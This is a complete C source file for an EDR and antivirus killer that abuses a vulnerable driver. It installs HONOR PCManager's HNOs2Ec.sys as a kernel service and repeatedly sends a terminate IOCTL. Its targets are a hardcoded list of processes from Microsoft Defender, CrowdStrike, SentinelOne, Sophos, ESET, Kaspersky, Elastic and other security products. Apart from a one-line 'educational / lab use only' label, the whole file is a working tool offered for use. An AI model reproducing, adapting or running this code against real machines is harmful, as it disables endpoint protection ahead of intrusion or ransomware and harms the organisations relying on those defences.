/*
 * HNOs2Ec-Killer-C
 * User-mode BYOVD process terminator for HNOs2Ec.sys (HONOR PCManager).
 *
 * Educational / lab use only.
 *
 * Usage:
 *   HNOs2Ec-Killer-C.exe [--attach] [--once] [extra_process.exe ...]
 *
 * Default mode:
 *   - Installs and starts HNOs2Ec.sys as a kernel service
 *   - Opens \\.\HNOs2EcX64
 *   - Repeatedly scans for the target process names and sends IOCTL 0x22400C
 *     with the target PID, killing them every time they come back
 *   - Press Ctrl+C to stop and clean up the service
 *
 * --attach:
 *   - Assumes the driver is already loaded; only opens the device and runs.
 */

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <tlhelp32.h>
#include <stdio.h>
#include <string.h>
#include <stdlib.h>

/* ------------------------------------------------------------------------- */
/* Configuration - edit these if needed                                      */
/* ------------------------------------------------------------------------- */

#define SERVICE_NAME        "HNOs2EcKiller"
#define DRIVER_FILE_NAME    "HNOs2Ec.sys"
#define DEVICE_PATH         "\\\\.\\HNOs2EcX64"
#define IOCTL_HNOS2EC_TERMINATE 0x22400C
#define POLL_INTERVAL_MS    500
#define MAX_TARGETS         256
#define MAX_TARGET_LEN      260

/*
 * EDIT THIS LIST: add/remove EDR/AV process names you want terminated.
 * Matching is case-insensitive and re-applied on every loop iteration.
 */
static const char* const kDefaultTargets[] =
{
    /* Microsoft Defender / MDE / Sense */
    "MsMpEng.exe",
    "NisSrv.exe",
    "MpDefenderCoreService.exe",
    "MsSense.exe",
    "SenseIR.exe",
    "SenseCncProxy.exe",
    "SecurityHealthService.exe",
    "SgrmBroker.exe",
    "SgrmAgent.exe",

    /* CrowdStrike Falcon */
    "CSFalconService.exe",
    "CSFalconContainer.exe",

    /* SentinelOne */
    "SentinelAgent.exe",
    "SentinelServiceHost.exe",
    "SentinelStaticEngine.exe",
    "SentinelAgentWorker.exe",

    /* Cylance / BlackBerry */
    "CylanceSvc.exe",
    "CyOptics.exe",
    "CyProtect.exe",

    /* FireEye / Trellix */
    "xagt.exe",
    "mfehidk.exe",
    "mfemms.exe",

    /* Sophos */
    "hmpalert.exe",
    "savservice.exe",
    "SophosHealth.exe",

    /* Carbon Black / VMware */
    "cb.exe",
    "CbDefense.exe",
    "RepMgr.exe",
    "RepUx.exe",
    "RepUtils.exe",

    /* ESET */
    "ekrn.exe",
    "egui.exe",

    /* Cortex XDR / Palo Alto */
    "cyserver.exe",
    "Cyvrlpc.exe",

    /* Trend Micro */
    "TmListen.exe",
    "NTRtScan.exe",

    /* Kaspersky */
    "avp.exe",
    "avpui.exe",

    /* Elastic */
    "elastic-endpoint.exe",
};

/* ------------------------------------------------------------------------- */
/* Globals                                                                   */
/* ------------------------------------------------------------------------- */

static char g_targets[MAX_TARGETS][MAX_TARGET_LEN];
static size_t g_targetCount = 0;

static volatile BOOL g_stop = FALSE;
static SC_HANDLE g_scm = NULL;
static SC_HANDLE g_svc = NULL;
static BOOL g_serviceCreated = FALSE;

static BOOL WINAPI CtrlHandler(DWORD ctrlType)
{
    switch (ctrlType)
    {
    case CTRL_C_EVENT:
    case CTRL_BREAK_EVENT:
    case CTRL_CLOSE_EVENT:
    case CTRL_SHUTDOWN_EVENT:
        g_stop = TRUE;
        return TRUE;
    default:
        return FALSE;
    }
}

static void TrimLine(char* s)
{
    size_t n = strlen(s);
    while (n > 0 && (s[n - 1] == '\r' || s[n - 1] == '\n' ||
                     s[n - 1] == ' '  || s[n - 1] == '\t'))
    {
        s[--n] = '\0';
    }

    char* p = s;
    while (*p == ' ' || *p == '\t')
    {
        p++;
    }
    if (p != s)
    {
        memmove(s, p, strlen(p) + 1);
    }
}

static BOOL AddTarget(const char* rawName)
{
    char name[MAX_TARGET_LEN];

    if (rawName == NULL)
    {
        return FALSE;
    }

    if (strncpy_s(name, sizeof(name), rawName, _TRUNCATE) != 0)
    {
        return FALSE;
    }

    TrimLine(name);
    if (name[0] == '\0' || name[0] == '#')
    {
        return FALSE;
    }

    for (size_t i = 0; i < g_targetCount; i++)
    {
        if (_stricmp(g_targets[i], name) == 0)
        {
            return FALSE;
        }
    }

    if (g_targetCount >= MAX_TARGETS)
    {
        return FALSE;
    }

    strncpy_s(g_targets[g_targetCount], MAX_TARGET_LEN, name, _TRUNCATE);
    g_targetCount++;
    return TRUE;
}

static void LoadDefaultTargets(void)
{
    const size_t count = sizeof(kDefaultTargets) / sizeof(kDefaultTargets[0]);
    for (size_t i = 0; i < count; i++)
    {
        AddTarget(kDefaultTargets[i]);
    }
}

static BOOL GetExeDirectory(char* dir, size_t dirSize)
{
    char path[MAX_PATH];
    DWORD len = GetModuleFileNameA(NULL, path, MAX_PATH);
    if (len == 0 || len >= MAX_PATH)
    {
        return FALSE;
    }

    char* slash = strrchr(path, '\\');
    if (slash == NULL)
    {
        return FALSE;
    }

    if (slash == path + 2 && path[1] == ':')
    {
        slash[1] = '\0'; /* root of drive, keep trailing backslash */
    }
    else
    {
        *slash = '\0';
    }

    return strncpy_s(dir, dirSize, path, _TRUNCATE) == 0;
}

static void LoadTargetsFile(const char* exeDir)
{
    char path[MAX_PATH];
    if (_snprintf_s(path, sizeof(path), _TRUNCATE, "%s\\targets.txt", exeDir) < 0)
    {
        return;
    }

    FILE* f = NULL;
    if (fopen_s(&f, path, "r") != 0 || f == NULL)
    {
        return; /* optional file */
    }

    char line[MAX_TARGET_LEN];
    size_t added = 0;
    while (fgets(line, sizeof(line), f) != NULL)
    {
        if (AddTarget(line))
        {
            added++;
        }
    }
    fclose(f);

    printf("[*] Loaded %zu extra target(s) from %s\n", added, path);
}

static void PrintUsage(const char* exeName)
{
    printf("Usage: %s [--attach] [--once] [extra_process.exe ...]\n", exeName);
    printf("  --attach, -a   Driver is already loaded; skip service create/start\n");
    printf("  --once         Scan and terminate matching processes once, then exit\n");
    printf("  -h, --help     Show this help\n");
    printf("  Any other argument is added as an extra target process name.\n");
    printf("\n");
    printf("Default targets are compiled into main.c (kDefaultTargets).\n");
    printf("You can also create a 'targets.txt' next to this EXE (one process name per line).\n");
}

static BOOL StartDriverService(const char* sysPath)
{
    g_scm = OpenSCManagerA(NULL, NULL, SC_MANAGER_CONNECT | SC_MANAGER_CREATE_SERVICE);
    if (g_scm == NULL)
    {
        printf("[-] OpenSCManager failed: %lu (run elevated as Administrator)\n", GetLastError());
        return FALSE;
    }

    g_svc = CreateServiceA(
        g_scm,
        SERVICE_NAME,
        SERVICE_NAME,
        SERVICE_START | SERVICE_STOP | SERVICE_QUERY_STATUS | DELETE,
        SERVICE_KERNEL_DRIVER,
        SERVICE_DEMAND_START,
        SERVICE_ERROR_NORMAL,
        sysPath,
        NULL, NULL, NULL, NULL, NULL);

    if (g_svc == NULL)
    {
        DWORD err = GetLastError();
        if (err == ERROR_SERVICE_EXISTS)
        {
            printf("[*] Service '%s' already exists, opening...\n", SERVICE_NAME);
            g_svc = OpenServiceA(g_scm, SERVICE_NAME,
                                 SERVICE_START | SERVICE_STOP | SERVICE_QUERY_STATUS | DELETE);
            if (g_svc == NULL)
            {
                printf("[-] OpenService failed: %lu\n", GetLastError());
                return FALSE;
            }
        }
        else
        {
            printf("[-] CreateService failed: %lu\n", err);
            return FALSE;
        }
    }
    else
    {
        g_serviceCreated = TRUE;
        printf("[+] Service '%s' created\n", SERVICE_NAME);
    }

    if (!StartServiceA(g_svc, 0, NULL))
    {
        DWORD err = GetLastError();
        if (err == ERROR_SERVICE_ALREADY_RUNNING)
        {
            printf("[*] Driver service already running\n");
        }
        else
        {
            printf("[-] StartService failed: %lu\n", err);
            return FALSE;
        }
    }
    else
    {
        printf("[+] Driver service started\n");
    }

    return TRUE;
}

static void CleanupDriverService(void)
{
    if (g_svc != NULL)
    {
        SERVICE_STATUS status;
        if (ControlService(g_svc, SERVICE_CONTROL_STOP, &status))
        {
            printf("[*] Driver service stop requested\n");
        }
        else
        {
            DWORD err = GetLastError();
            if (err != ERROR_SERVICE_NOT_ACTIVE)
            {
                printf("[!] ControlService failed: %lu\n", err);
            }
        }

        if (g_serviceCreated)
        {
            if (DeleteService(g_svc))
            {
                printf("[*] Driver service deleted\n");
            }
            else
            {
                printf("[!] DeleteService failed: %lu\n", GetLastError());
            }
        }

        CloseServiceHandle(g_svc);
        g_svc = NULL;
    }

    if (g_scm != NULL)
    {
        CloseServiceHandle(g_scm);
        g_scm = NULL;
    }
}

static BOOL IsTargetProcess(const char* exeName)
{
    for (size_t i = 0; i < g_targetCount; i++)
    {
        if (_stricmp(g_targets[i], exeName) == 0)
        {
            return TRUE;
        }
    }
    return FALSE;
}

static BOOL TerminateWithDriver(HANDLE device, DWORD pid)
{
    DWORD bytesReturned = 0;
    BOOL ok = DeviceIoControl(
        device,
        IOCTL_HNOS2EC_TERMINATE,
        &pid,
        sizeof(pid),
        NULL,
        0,
        &bytesReturned,
        NULL);

    return ok;
}

static void KillMatchingProcesses(HANDLE device)
{
    HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snapshot == INVALID_HANDLE_VALUE)
    {
        printf("[!] CreateToolhelp32Snapshot failed: %lu\n", GetLastError());
        return;
    }

    const DWORD selfPid = GetCurrentProcessId();
    PROCESSENTRY32 pe;
    ZeroMemory(&pe, sizeof(pe));
    pe.dwSize = sizeof(pe);

    if (Process32First(snapshot, &pe))
    {
        do
        {
            if (pe.th32ProcessID <= 4 || pe.th32ProcessID == selfPid)
            {
                continue;
            }

            if (!IsTargetProcess(pe.szExeFile))
            {
                continue;
            }

            printf("[*] Terminating %s (PID %lu)...\n",
                   pe.szExeFile, (unsigned long)pe.th32ProcessID);

            if (TerminateWithDriver(device, pe.th32ProcessID))
            {
                printf("[+] IOCTL sent for PID %lu\n", (unsigned long)pe.th32ProcessID);
            }
            else
            {
                printf("[-] IOCTL failed for PID %lu: error %lu\n",
                       (unsigned long)pe.th32ProcessID, GetLastError());
            }
        } while (Process32Next(snapshot, &pe));
    }

    CloseHandle(snapshot);
}

int main(int argc, char* argv[])
{
    BOOL attachMode = FALSE;
    BOOL once = FALSE;

    LoadDefaultTargets();

    printf("[*] HNOs2Ec-Killer-C (driver: %s, device: %s)\n", DRIVER_FILE_NAME, DEVICE_PATH);

    char exeDir[MAX_PATH] = { 0 };
    if (GetExeDirectory(exeDir, sizeof(exeDir)))
    {
        LoadTargetsFile(exeDir);
    }
    else
    {
        strncpy_s(exeDir, sizeof(exeDir), ".", _TRUNCATE);
    }

    for (int i = 1; i < argc; i++)
    {
        if (_stricmp(argv[i], "--attach") == 0 || _stricmp(argv[i], "-a") == 0)
        {
            attachMode = TRUE;
        }
        else if (_stricmp(argv[i], "--once") == 0)
        {
            once = TRUE;
        }
        else if (_stricmp(argv[i], "--help") == 0 || _stricmp(argv[i], "-h") == 0)
        {
            PrintUsage(argv[0]);
            return 0;
        }
        else
        {
            AddTarget(argv[i]);
        }
    }

    printf("[*] Target process names: %zu\n", g_targetCount);
    if (g_targetCount == 0)
    {
        printf("[-] No target process names configured\n");
        return 1;
    }

    if (!attachMode)
    {
        char sysPath[MAX_PATH];
        if (_snprintf_s(sysPath, sizeof(sysPath), _TRUNCATE, "%s\\%s", exeDir, DRIVER_FILE_NAME) < 0)
        {
            printf("[-] Failed to build driver path\n");
            return 1;
        }

        printf("[*] Loading driver service with %s\n", sysPath);
        if (!StartDriverService(sysPath))
        {
            CleanupDriverService();
            return 1;
        }
    }
    else
    {
        printf("[*] Attach mode: assuming driver is already loaded\n");
    }

    HANDLE device = CreateFileA(
        DEVICE_PATH,
        GENERIC_READ | GENERIC_WRITE,
        FILE_SHARE_READ | FILE_SHARE_WRITE,
        NULL,
        OPEN_EXISTING,
        0,
        NULL);

    if (device == INVALID_HANDLE_VALUE)
    {
        printf("[-] Failed to open %s: error %lu\n", DEVICE_PATH, GetLastError());
        if (!attachMode)
        {
            CleanupDriverService();
        }
        return 1;
    }

    printf("[+] Opened %s\n", DEVICE_PATH);
    SetConsoleCtrlHandler(CtrlHandler, TRUE);

    do
    {
        KillMatchingProcesses(device);

        if (once || g_stop)
        {
            break;
        }

        DWORD waited = 0;
        while (!g_stop && waited < POLL_INTERVAL_MS)
        {
            Sleep(100);
            waited += 100;
        }
    } while (!g_stop);

    printf("[*] Stopping...\n");
    CloseHandle(device);

    if (!attachMode)
    {
        CleanupDriverService();
    }

    printf("[*] Done\n");
    return 0;
}
